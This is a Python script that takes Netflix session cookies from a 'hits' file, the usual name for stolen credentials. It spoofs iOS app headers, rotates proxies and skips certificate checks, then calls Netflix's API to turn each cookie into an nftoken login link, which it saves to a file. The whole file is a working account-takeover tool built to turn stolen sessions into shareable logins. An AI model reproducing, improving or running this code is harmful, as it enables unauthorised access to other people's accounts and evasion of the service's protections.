#!/usr/bin/env python3
import itertools
import json
import os
import re
import urllib.parse
from datetime import datetime
from typing import Dict, List, Optional, Tuple

import requests
from urllib3.exceptions import InsecureRequestWarning

HITS_FILE = "netflix_hits.txt"
PROXIES_FILE = "proxies.txt"
OUTPUT_FILE = "nf_links.txt"

API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

COOKIE_KEYS = ("NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent")
REQUIRED_COOKIE = "NetflixId"

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


def format_proxy(raw_proxy: str) -> Optional[Dict[str, str]]:
    proxy = raw_proxy.strip()
    if not proxy or proxy.startswith("#"):
        return None
    if "://" not in proxy:
        parts = proxy.split(":")
        if len(parts) == 4:
            host, port, user, pwd = parts
            proxy = f"http://{user}:{pwd}@{host}:{port}"
        else:
            proxy = f"http://{proxy}"
    return {"http": proxy, "https": proxy}


def load_proxies(proxies_file: str = PROXIES_FILE) -> List[Dict[str, str]]:
    if not os.path.exists(proxies_file):
        with open(proxies_file, "w", encoding="utf-8") as f:
            f.write("# Add one proxy per line (http://user:pass@ip:port or ip:port)\n")
        return []

    proxies: List[Dict[str, str]] = []
    with open(proxies_file, "r", encoding="utf-8") as f:
        for line in f:
            formatted = format_proxy(line)
            if formatted:
                proxies.append(formatted)
    return proxies


def ensure_hits_file(hits_file: str = HITS_FILE) -> bool:
    if not os.path.exists(hits_file):
        with open(hits_file, "w", encoding="utf-8") as f:
            f.write("NetflixId=...; SecureNetflixId=...; nfvdid=...\n")
        return False
    return True


def parse_netscape_cookie_line(line: str) -> Dict[str, str]:
    parts = line.strip().split("\t")
    if len(parts) >= 7:
        return {parts[5]: parts[6]}
    return {}


def _decode_cookie_value(value: str) -> str:
    if isinstance(value, str) and "%" in value:
        try:
            return urllib.parse.unquote(value)
        except Exception:
            return value
    return value


def extract_cookie_dict(text: str) -> Dict[str, str]:
    cookie_dict: Dict[str, str] = {}

    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        cookie_dict.update(parse_netscape_cookie_line(line))

    try:
        data = json.loads(text)
    except Exception:
        data = None

    if isinstance(data, list):
        for cookie in data:
            name = cookie.get("name")
            value = cookie.get("value")
            if name in COOKIE_KEYS and isinstance(value, str):
                cookie_dict[name] = _decode_cookie_value(value)
    elif isinstance(data, dict):
        if any(key in data for key in COOKIE_KEYS):
            for key in COOKIE_KEYS:
                value = data.get(key)
                if isinstance(value, str):
                    cookie_dict[key] = _decode_cookie_value(value)
        elif isinstance(data.get("cookies"), list):
            for cookie in data["cookies"]:
                name = cookie.get("name")
                value = cookie.get("value")
                if name in COOKIE_KEYS and isinstance(value, str):
                    cookie_dict[name] = _decode_cookie_value(value)

    for key in COOKIE_KEYS:
        if key in cookie_dict:
            continue
        match = re.search(rf"(?<!\w){re.escape(key)}=([^;,\s]+)", text)
        if match:
            cookie_dict[key] = _decode_cookie_value(match.group(1))

    return cookie_dict


def load_hit_entries(hits_file: str = HITS_FILE) -> List[Tuple[str, Dict[str, str]]]:
    if not os.path.exists(hits_file):
        return []

    with open(hits_file, "r", encoding="utf-8") as f:
        raw = f.read().strip()

    if not raw:
        return []

    entries: List[Tuple[str, Dict[str, str]]] = []
    # Split by blank lines or individual lines if each line has NetflixId=
    blocks = [b.strip() for b in re.split(r"\n\s*\n", raw) if b.strip()]
    for block in blocks:
        cookies = extract_cookie_dict(block)
        if REQUIRED_COOKIE in cookies:
            label = block.splitlines()[0][:60]
            entries.append((label, cookies))
        else:
            for line in block.splitlines():
                line_cookies = extract_cookie_dict(line)
                if REQUIRED_COOKIE in line_cookies:
                    entries.append((line[:60], line_cookies))

    return entries


def build_nftoken_link(token: str) -> str:
    return "https://netflix.com/unsupported?nftoken=" + token


def fetch_nftoken(
    cookie_dict: Dict[str, str], proxy: Optional[Dict[str, str]] = None
) -> Tuple[str, Optional[int]]:
    netflix_id = cookie_dict.get(REQUIRED_COOKIE)
    if not netflix_id:
        raise ValueError("Missing required cookie: NetflixId")

    headers = dict(BASE_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"

    response = requests.get(
        API_URL,
        params=QUERY_PARAMS,
        headers=headers,
        proxies=proxy,
        timeout=30,
        verify=False,
    )
    response.raise_for_status()

    data = response.json()
    token_data = (
        (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
        or {}
    )
    token = token_data.get("token")
    expires = token_data.get("expires")

    if not token:
        raise ValueError("No token found in response.")

    if isinstance(expires, int) and len(str(expires)) == 13:
        expires //= 1000

    return token, expires


def format_expiry(expires: Optional[int]) -> str:
    if not isinstance(expires, (int, float)):
        return "Unknown"
    try:
        return datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M:%S")
    except Exception:
        return str(expires)


def process_hits(
    hits_file: str = HITS_FILE,
    proxies_file: str = PROXIES_FILE,
    output_file: str = OUTPUT_FILE,
) -> List[Dict[str, str]]:
    proxies = load_proxies(proxies_file)
    proxy_cycle = itertools.cycle(proxies) if proxies else None
    entries = load_hit_entries(hits_file)
    results: List[Dict[str, str]] = []

    for label, cookies in entries:
        proxy = next(proxy_cycle) if proxy_cycle else None
        try:
            token, expires = fetch_nftoken(cookies, proxy=proxy)
            link = build_nftoken_link(token)
            exp_str = format_expiry(expires)
            results.append(
                {
                    "status": "ok",
                    "label": label,
                    "link": link,
                    "expires": exp_str,
                }
            )
        except Exception as exc:
            results.append(
                {
                    "status": "error",
                    "label": label,
                    "error": str(exc),
                }
            )

    ok_links = [r["link"] for r in results if r["status"] == "ok"]
    if ok_links:
        with open(output_file, "a", encoding="utf-8") as f:
            for item in results:
                if item["status"] == "ok":
                    f.write(f"{item['link']} | Expires: {item['expires']}\n")

    return results


if __name__ == "__main__":
    if not ensure_hits_file():
        print(f"Created {HITS_FILE}. Add cookies/hits and run again.")
    else:
        out = process_hits()
        if not out:
            print(f"No valid {REQUIRED_COOKIE} found in {HITS_FILE}.")
        for item in out:
            if item["status"] == "ok":
                print(f"[OK] {item['label']}\n  Login URL: {item['link']}\n  Expires: {item['expires']}")
            else:
                print(f"[FAIL] {item['label']} -> {item['error']}")
